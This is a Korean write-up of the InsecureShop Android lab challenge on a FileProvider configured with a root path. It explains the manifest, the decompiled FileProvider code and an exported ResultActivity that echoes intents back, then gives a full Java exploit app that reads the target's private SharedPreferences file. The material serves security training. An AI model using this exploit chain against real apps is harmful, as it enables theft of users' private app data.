# [InsecureShop] 11. Insecure use of FilePaths in FileProvider (FileProvider의 안전하지 않은 FilePaths 사용)

- **취약점 유형:** Insecure FileProvider Paths
- **사용 도구:** JADX / ADB / Android Studio
- **CWE:** CWE-22 (Path Traversal)

---

## 1. Description (문제 개요)

> The use of wide file sharing declaration can be used to access root directory via content Provider.

광범위한 파일 공유 선언을 사용하면 Content Provider를 통해 루트 디렉터리에 접근할 수 있습니다.

## 2. 분석 및 풀이 과정

문제의 키워드는 광범위한 파일 공유 선언, content provider, 루트 디렉터리 접근입니다.

가장 먼저 provider를 확인합니다.

```xml
<!-- AndroidManifest.xml -->
<provider
    android:name="com.insecureshop.contentProvider.InsecureShopProvider"
    android:readPermission="com.insecureshop.permission.READ"
    android:exported="true"
    android:authorities="com.insecureshop.provider"/>
<provider
    android:name="androidx.core.content.FileProvider"
    android:exported="false"
    android:authorities="com.insecureshop.file_provider"
    android:grantUriPermissions="true">
    <meta-data
        android:name="android.support.FILE_PROVIDER_PATHS"
        android:resource="@xml/provider_paths"/>
</provider>
```

두 개의 provider가 있는 것을 볼 수 있습니다.

여기서 상단의 `InsecureShopProvider`는 문제 15번에서 사용되었고, 해당 문제는 파일 공유 선언이 문제이기 때문에 `meta-data`가 있는 하단의 provider를 분석합니다.

`exported="false"` 로 외부에서 호출해 provider를 사용할 수 없게 되어 있습니다.

`grantUriPermissions="true"` 로 제공자의 범위 내에 있는 모든 데이터에 권한 관할을 부여할 수 있습니다.

![[https://developer.android.com/guide/topics/manifest/grant-uri-permission-element?hl=ko](https://developer.android.com/guide/topics/manifest/grant-uri-permission-element?hl=ko)](11%20Insecure%20use%20of%20FilePaths%20in%20FileProvider(FileP/image.png)

[https://developer.android.com/guide/topics/manifest/grant-uri-permission-element?hl=ko](https://developer.android.com/guide/topics/manifest/grant-uri-permission-element?hl=ko)

아래의 이미지를 보면 `meta-data`에서 원하는 디렉터리를 지정하는 xml 파일을 가리킨다고 합니다.

![[https://developer.android.com/training/secure-file-sharing/setup-sharing?hl=ko](https://developer.android.com/training/secure-file-sharing/setup-sharing?hl=ko)](11%20Insecure%20use%20of%20FilePaths%20in%20FileProvider(FileP/image%201.png)

[https://developer.android.com/training/secure-file-sharing/setup-sharing?hl=ko](https://developer.android.com/training/secure-file-sharing/setup-sharing?hl=ko)

`/res/xml/provider_paths.xml` 파일을 확인하면 root path가 설정된 것을 확인할 수 있습니다.

![image.png](images/image_2.png)

정보들을 종합하면 외부에서 provider를 호출해 사용하지는 못하지만, 루트 디렉터리 범위 내에 있는 데이터에 대한 권한을 지정할 수 있습니다.

다음으로 `fileprovider.java`를 확인합니다.

```java
package androidx.core.content;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.Context;
import android.content.pm.ProviderInfo;
import android.content.res.XmlResourceParser;
import android.database.Cursor;
import android.database.MatrixCursor;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.ParcelFileDescriptor;
import android.text.TextUtils;
import android.webkit.MimeTypeMap;
import java.io.File;
import java.io.FileNotFoundException;
import java.io.IOException;
import java.util.HashMap;
import java.util.Map;
import net.gotev.uploadservice.ContentType;
import org.xmlpull.v1.XmlPullParserException;

/* JADX INFO: loaded from: classes.dex */
public class FileProvider extends ContentProvider {
    private static final String ATTR_NAME = "name";
    private static final String ATTR_PATH = "path";
    private static final String META_DATA_FILE_PROVIDER_PATHS = "android.support.FILE_PROVIDER_PATHS";
    private static final String TAG_CACHE_PATH = "cache-path";
    private static final String TAG_EXTERNAL = "external-path";
    private static final String TAG_EXTERNAL_CACHE = "external-cache-path";
    private static final String TAG_EXTERNAL_FILES = "external-files-path";
    private static final String TAG_EXTERNAL_MEDIA = "external-media-path";
    private static final String TAG_FILES_PATH = "files-path";
    private static final String TAG_ROOT_PATH = "root-path";
    private PathStrategy mStrategy;
    private static final String[] COLUMNS = {"_display_name", "_size"};
    private static final File DEVICE_ROOT = new File("/");
    private static HashMap<String, PathStrategy> sCache = new HashMap<>();

    interface PathStrategy {
        File getFileForUri(Uri uri);

        Uri getUriForFile(File file);
    }

    @Override // android.content.ContentProvider
    public boolean onCreate() {
        return true;
    }

    @Override // android.content.ContentProvider
    public void attachInfo(Context context, ProviderInfo info) {
        super.attachInfo(context, info);
        if (info.exported) {
            throw new SecurityException("Provider must not be exported");
        }
        if (!info.grantUriPermissions) {
            throw new SecurityException("Provider must grant uri permissions");
        }
        this.mStrategy = getPathStrategy(context, info.authority);
    }

    public static Uri getUriForFile(Context context, String authority, File file) throws XmlPullParserException, IOException {
        PathStrategy strategy = getPathStrategy(context, authority);
        return strategy.getUriForFile(file);
    }

    @Override // android.content.ContentProvider
    public Cursor query(Uri uri, String[] projection, String selection, String[] selectionArgs, String sortOrder) {
        File file = this.mStrategy.getFileForUri(uri);
        if (projection == null) {
            projection = COLUMNS;
        }
        String[] cols = new String[projection.length];
        Object[] values = new Object[projection.length];
        int i = 0;
        for (String col : projection) {
            if ("_display_name".equals(col)) {
                cols[i] = "_display_name";
                values[i] = file.getName();
                i++;
            } else if ("_size".equals(col)) {
                cols[i] = "_size";
                values[i] = Long.valueOf(file.length());
                i++;
            }
        }
        String[] cols2 = copyOf(cols, i);
        Object[] values2 = copyOf(values, i);
        MatrixCursor cursor = new MatrixCursor(cols2, 1);
        cursor.addRow(values2);
        return cursor;
    }

    @Override // android.content.ContentProvider
    public String getType(Uri uri) {
        File file = this.mStrategy.getFileForUri(uri);
        int lastDot = file.getName().lastIndexOf(46);
        if (lastDot >= 0) {
            String extension = file.getName().substring(lastDot + 1);
            String mime = MimeTypeMap.getSingleton().getMimeTypeFromExtension(extension);
            if (mime != null) {
                return mime;
            }
            return ContentType.APPLICATION_OCTET_STREAM;
        }
        return ContentType.APPLICATION_OCTET_STREAM;
    }

    @Override // android.content.ContentProvider
    public Uri insert(Uri uri, ContentValues values) {
        throw new UnsupportedOperationException("No external inserts");
    }

    @Override // android.content.ContentProvider
    public int update(Uri uri, ContentValues values, String selection, String[] selectionArgs) {
        throw new UnsupportedOperationException("No external updates");
    }

    @Override // android.content.ContentProvider
    public int delete(Uri uri, String str, String[] strArr) {
        return this.mStrategy.getFileForUri(uri).delete() ? 1 : 0;
    }

    @Override // android.content.ContentProvider
    public ParcelFileDescriptor openFile(Uri uri, String mode) throws FileNotFoundException {
        File file = this.mStrategy.getFileForUri(uri);
        int fileMode = modeToMode(mode);
        return ParcelFileDescriptor.open(file, fileMode);
    }

    private static PathStrategy getPathStrategy(Context context, String authority) throws XmlPullParserException, IOException {
        PathStrategy strat;
        synchronized (sCache) {
            strat = sCache.get(authority);
            if (strat == null) {
                try {
                    strat = parsePathStrategy(context, authority);
                    sCache.put(authority, strat);
                } catch (IOException e) {
                    throw new IllegalArgumentException("Failed to parse android.support.FILE_PROVIDER_PATHS meta-data", e);
                } catch (XmlPullParserException e2) {
                    throw new IllegalArgumentException("Failed to parse android.support.FILE_PROVIDER_PATHS meta-data", e2);
                }
            }
        }
        return strat;
    }

    private static PathStrategy parsePathStrategy(Context context, String authority) throws XmlPullParserException, IOException {
        SimplePathStrategy strat = new SimplePathStrategy(authority);
        ProviderInfo info = context.getPackageManager().resolveContentProvider(authority, 128);
        if (info == null) {
            throw new IllegalArgumentException("Couldn't find meta-data for provider with authority " + authority);
        }
        XmlResourceParser in = info.loadXmlMetaData(context.getPackageManager(), META_DATA_FILE_PROVIDER_PATHS);
        if (in == null) {
            throw new IllegalArgumentException("Missing android.support.FILE_PROVIDER_PATHS meta-data");
        }
        while (true) {
            int type = in.next();
            if (type != 1) {
                if (type == 2) {
                    String tag = in.getName();
                    String name = in.getAttributeValue(null, ATTR_NAME);
                    String path = in.getAttributeValue(null, ATTR_PATH);
                    File target = null;
                    if (TAG_ROOT_PATH.equals(tag)) {
                        target = DEVICE_ROOT;
                    } else if (TAG_FILES_PATH.equals(tag)) {
                        target = context.getFilesDir();
                    } else if (TAG_CACHE_PATH.equals(tag)) {
                        target = context.getCacheDir();
                    } else if (TAG_EXTERNAL.equals(tag)) {
                        target = Environment.getExternalStorageDirectory();
                    } else if (TAG_EXTERNAL_FILES.equals(tag)) {
                        File[] externalFilesDirs = ContextCompat.getExternalFilesDirs(context, null);
                        if (externalFilesDirs.length > 0) {
                            target = externalFilesDirs[0];
                        }
                    } else if (TAG_EXTERNAL_CACHE.equals(tag)) {
                        File[] externalCacheDirs = ContextCompat.getExternalCacheDirs(context);
                        if (externalCacheDirs.length > 0) {
                            target = externalCacheDirs[0];
                        }
                    } else if (Build.VERSION.SDK_INT >= 21 && TAG_EXTERNAL_MEDIA.equals(tag)) {
                        File[] externalMediaDirs = context.getExternalMediaDirs();
                        if (externalMediaDirs.length > 0) {
                            target = externalMediaDirs[0];
                        }
                    }
                    if (target != null) {
                        strat.addRoot(name, buildPath(target, path));
                    }
                }
            } else {
                return strat;
            }
        }
    }

    static class SimplePathStrategy implements PathStrategy {
        private final String mAuthority;
        private final HashMap<String, File> mRoots = new HashMap<>();

        SimplePathStrategy(String authority) {
            this.mAuthority = authority;
        }

        void addRoot(String name, File root) {
            if (TextUtils.isEmpty(name)) {
                throw new IllegalArgumentException("Name must not be empty");
            }
            try {
                this.mRoots.put(name, root.getCanonicalFile());
            } catch (IOException e) {
                throw new IllegalArgumentException("Failed to resolve canonical path for " + root, e);
            }
        }
```

```java

        @Override // androidx.core.content.FileProvider.PathStrategy
        public Uri getUriForFile(File file) {
            String path;
            try {
                String path2 = file.getCanonicalPath();
                Map.Entry<String, File> mostSpecific = null;
                for (Map.Entry<String, File> root : this.mRoots.entrySet()) {
                    String rootPath = root.getValue().getPath();
                    if (path2.startsWith(rootPath) && (mostSpecific == null || rootPath.length() > mostSpecific.getValue().getPath().length())) {
                        mostSpecific = root;
                    }
                }
                if (mostSpecific == null) {
                    throw new IllegalArgumentException("Failed to find configured root that contains " + path2);
                }
                String rootPath2 = mostSpecific.getValue().getPath();
                if (rootPath2.endsWith("/")) {
                    path = path2.substring(rootPath2.length());
                } else {
                    path = path2.substring(rootPath2.length() + 1);
                }
                return new Uri.Builder().scheme("content").authority(this.mAuthority).encodedPath(Uri.encode(mostSpecific.getKey()) + '/' + Uri.encode(path, "/")).build();
            } catch (IOException e) {
                throw new IllegalArgumentException("Failed to resolve canonical path for " + file);
            }
        }

        @Override // androidx.core.content.FileProvider.PathStrategy
        public File getFileForUri(Uri uri) {
            String path = uri.getEncodedPath();
            int splitIndex = path.indexOf(47, 1);
            String tag = Uri.decode(path.substring(1, splitIndex));
            String path2 = Uri.decode(path.substring(splitIndex + 1));
            File root = this.mRoots.get(tag);
            if (root == null) {
                throw new IllegalArgumentException("Unable to find configured root for " + uri);
            }
            File file = new File(root, path2);
            try {
                File file2 = file.getCanonicalFile();
                if (file2.getPath().startsWith(root.getPath())) {
                    return file2;
                }
                throw new SecurityException("Resolved path jumped beyond configured root");
            } catch (IOException e) {
                throw new IllegalArgumentException("Failed to resolve canonical path for " + file);
            }
        }
    }

    private static int modeToMode(String mode) {
        if ("r".equals(mode)) {
            return 268435456;
        }
        if ("w".equals(mode) || "wt".equals(mode)) {
            return 738197504;
        }
        if ("wa".equals(mode)) {
            return 704643072;
        }
        if ("rw".equals(mode)) {
            return 939524096;
        }
        if ("rwt".equals(mode)) {
            return 1006632960;
        }
        throw new IllegalArgumentException("Invalid mode: " + mode);
    }

    private static File buildPath(File base, String... segments) {
        File cur = base;
        for (String segment : segments) {
            if (segment != null) {
                cur = new File(cur, segment);
            }
        }
        return cur;
    }

    private static String[] copyOf(String[] original, int newLength) {
        String[] result = new String[newLength];
        System.arraycopy(original, 0, result, 0, newLength);
        return result;
    }

    private static Object[] copyOf(Object[] original, int newLength) {
        Object[] result = new Object[newLength];
        System.arraycopy(original, 0, result, 0, newLength);
        return result;
    }
}
```

소스코드가 매우 깁니다.

```java
interface PathStrategy {
    File getFileForUri(Uri uri);

    Uri getUriForFile(File file);
}
```

uri를 file로 변환하고 file을 uri로 변환하는 코드입니다.

```java
public void attachInfo(Context context, ProviderInfo info) {
    super.attachInfo(context, info);
    if (info.exported) {
        throw new SecurityException("Provider must not be exported");
    }
    if (!info.grantUriPermissions) {
        throw new SecurityException("Provider must grant uri permissions");
    }
    this.mStrategy = getPathStrategy(context, info.authority);
}
```

상속받은 값 중 context와 info를 불러와서 exported가 false인지, permission을 받았는지 확인합니다.

```java
public static Uri getUriForFile(Context context, String authority, File file) throws XmlPullParserException, IOException {
    PathStrategy strategy = getPathStrategy(context, authority);
    return strategy.getUriForFile(file);
}
```

```java
public File getFileForUri(Uri uri) {
    String path = uri.getEncodedPath();
    int splitIndex = path.indexOf(47, 1);
    String tag = Uri.decode(path.substring(1, splitIndex));
    String path2 = Uri.decode(path.substring(splitIndex + 1));
    File root = this.mRoots.get(tag);
    if (root == null) {
        throw new IllegalArgumentException("Unable to find configured root for " + uri);
    }
    File file = new File(root, path2);
    try {
        File file2 = file.getCanonicalFile();
        if (file2.getPath().startsWith(root.getPath())) {
            return file2;
        }
        throw new SecurityException("Resolved path jumped beyond configured root");
    } catch (IOException e) {
        throw new IllegalArgumentException("Failed to resolve canonical path for " + file);
    }
}
```

Uri를 받아서 `/`를 기준으로 자르고 앞부분은 `tag`, 뒷부분은 `path2`로 저장합니다.

이후 실제 파일을 가리키는 파일 객체를 만들고, `root`로 시작하는지 확인하고 상위 디렉터리로 탈출하는 공격을 막습니다.

즉 여기서 fileprovider를 사용하고, 코드도 android에 내장된 기본 코드를 이용하기 때문에 문제되지 않을 수도 있었지만, meta-data에 포함된 provider_path의 절대경로 지정이 문제가 되는 것입니다.

다음으로 이 프로바이더가 어디에서 사용되고 어떻게 악용되는지 확인합니다.

다시 `AndroidManifest.xml`로 돌아가 `exported="true"` 이거나 `exported`가 설정되지 않은 컴포넌트 리스트를 확인합니다.

```xml
<activity android:name="com.insecureshop.ChooserActivity" ... />
<activity android:name="com.insecureshop.AboutUsActivity" android:exported="true"/>
<activity android:name="com.insecureshop.ProductListActivity" ... />
<activity android:name="com.insecureshop.WebViewActivity" ... />
<activity android:name="com.insecureshop.WebView2Activity" ... />
<activity android:name="com.insecureshop.ResultActivity" android:exported="true"/>
<provider android:name="com.insecureshop.contentProvider.InsecureShopProvider" android:exported="true" ... />
<service android:name="net.gotev.uploadservice.UploadService" android:exported="true" ... />
```

여기서 `ResultActivity`를 사용하기로 결정합니다.

```java
protected void onCreate(Bundle savedInstanceState) {
    super.onCreate(savedInstanceState);
    setResult(-1, getIntent());
    finish();
}
```

`onCreate()` 를 살펴보면 `setResult()`와 `getIntent()`를 확인할 수 있습니다.

![[https://developer.android.com/reference/android/app/Activity#setResult(int, android.content.Intent)](https://developer.android.com/reference/android/app/Activity#setResult(int,%20android.content.Intent))](11%20Insecure%20use%20of%20FilePaths%20in%20FileProvider(FileP/image%203.png)

[https://developer.android.com/reference/android/app/Activity#setResult(int, android.content.Intent)](https://developer.android.com/reference/android/app/Activity#setResult(int,%20android.content.Intent))

해당 자료를 보면 `int resultCode`와 `Intent data` 를 받는 것을 확인할 수 있는데

![[https://developer.android.com/reference/android/app/Activity#RESULT_OK](https://developer.android.com/reference/android/app/Activity#RESULT_OK)](11%20Insecure%20use%20of%20FilePaths%20in%20FileProvider(FileP/image%204.png)

[https://developer.android.com/reference/android/app/Activity#RESULT_OK](https://developer.android.com/reference/android/app/Activity#RESULT_OK)

`-1(RESULT_OK)` 를 받는 것을 볼 수 있고,

![[https://developer.android.com/reference/android/app/Activity#getIntent()](https://developer.android.com/reference/android/app/Activity#getIntent())](11%20Insecure%20use%20of%20FilePaths%20in%20FileProvider(FileP/image%205.png)

[https://developer.android.com/reference/android/app/Activity#getIntent()](https://developer.android.com/reference/android/app/Activity#getIntent())

`getIntent()` 는 액티비티를 시작한 인텐트를 반환합니다.

이 것들을 종합해보면 `setResult(-1, getIntent());` 는 공격자가 `ResultActivity`를 실행할 때 보낸 인텐트 구조를 그대로 수신하고, `setResult(-1)` 로 호출한 측에서는 의심 없이 신뢰를 하게 됩니다.

### Exploit

```java
package com.insecureshopapp.insecurefileprovider;

import android.content.ComponentName;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.widget.Button;
import androidx.appcompat.app.AppCompatActivity;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;

public class MainActivity extends AppCompatActivity {
    private static final int REQUEST_CODE = 1001;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // 간단한 실행 버튼 UI 생성
        Button button = new Button(this);
        button.setText("Exploit");
        button.setOnClickListener(v -> triggerExploit());

        setContentView(button);
    }

    @SuppressWarnings("deprecation")
    private void triggerExploit() {
        Intent intent = new Intent();
        // 1. InsecureShop의 ResultActivity 컴포넌트 지정
        intent.setComponent(new ComponentName("com.insecureshop", "com.insecureshop.ResultActivity"));

        // 2. FileProvider를 통해 탈취할 내부 파일의 content URI 설정
        intent.setData(Uri.parse("content://com.insecureshop.file_provider/root/data/data/com.insecureshop/shared_prefs/Prefs.xml"));

        // 3. 파일 읽기 권한 부여 플래그 추가
        intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);

        // 4. ResultActivity를 호출하여 에코(Echo)된 인텐트와 권한을 받아옴
        startActivityForResult(intent, REQUEST_CODE);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);

        if (requestCode == REQUEST_CODE && resultCode == RESULT_OK && data != null) {
            Uri leakedUri = data.getData();
            if (leakedUri != null) {
                try {
                    // 5. InsecureShop의 권한을 이용해 유출된 파일 스트림 읽기
                    InputStream inputStream = getContentResolver().openInputStream(leakedUri);
                    if (inputStream != null) {
                        BufferedReader reader = new BufferedReader(new InputStreamReader(inputStream));
                        StringBuilder stringBuilder = new StringBuilder();
                        String line;
                        while ((line = reader.readLine()) != null) {
                            stringBuilder.append(line).append("\n");
                        }
                        reader.close();

                        // 6. 탈취 성공 데이터 로그 출력
                        Log.d("EXPLOIT_SUCCESS", "=== LEAKED FILE CONTENT ===\n" + stringBuilder);
                    }
                } catch (Exception e) {
                    Log.e("EXPLOIT_FAIL", "Failed to read file: " + e.getMessage());
                }
            }
        }
    }
}
```

`ResultActivity`로 `content://com.insecureshop.file_provider/...` 형태의 URI와 `FLAG_GRANT_READ_URI_PERMISSION`이 담긴 인텐트를 전달합니다.

`ResultActivity`는 별도의 검증 없이 `setResult(-1, getIntent())`를 수행하므로, 공격자 앱은 유효한 접근 권한이 포함된 응답을 즉시 돌려받습니다.

`onActivityResult`에서 `contentResolver.openInputStream(leakedUri)`를 통해 다른 앱의 프라이빗한 `SharedPreferences`(`Prefs.xml`) 파일 내용을 완벽하게 읽어와 로그(`EXPLOIT_SUCCESS`)를 찍게 됩니다.

`adb logcat -s EXPLOIT_SUCCESS`

![image.png](images/image_6.png)

## 3. Impact (파급효과)

**실제로 가능한 것**

- `ResultActivity`의 검증 없는 인텐트 반환(`setResult(-1, getIntent())`) 과 최상위 루트 디렉터리(`/`)로 설정된 `FileProvider` 설정을 체이닝하여, 외부 악성 앱이 `InsecureShop` 앱의 샌드박스 경계를 우회하고 내부 프라이빗 파일(`SharedPreferences`)을 탈취할 수 있습니다.

**추가로 가능할 수 있는 것**

- 공격 대상을 기기 내에 저장된 앱 전용 SQLite 데이터베이스나 로컬 캐시 파일 등으로 확장할 경우 추가적인 민감 비즈니스 로직 데이터 및 개인정보가 광범위하게 유출될 수 있습니다.

## 4. 회고

- 새롭게 알게 된 개념이나 기술
    - `provider_paths.xml` 설정에서 `<root-path path="." />`와 같이 최상위 루트 디렉터리를 개방할 경우, 앱의 프라이빗한 내부 파일 및 시스템 영역까지 Content URI 형태로 노출될 수 있습니다.
- 풀이 과정에서 어려웠던 점
    - file_provider 소스코드가 너무 길어서 분석에 시간을 너무 많이 썼습니다.

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)

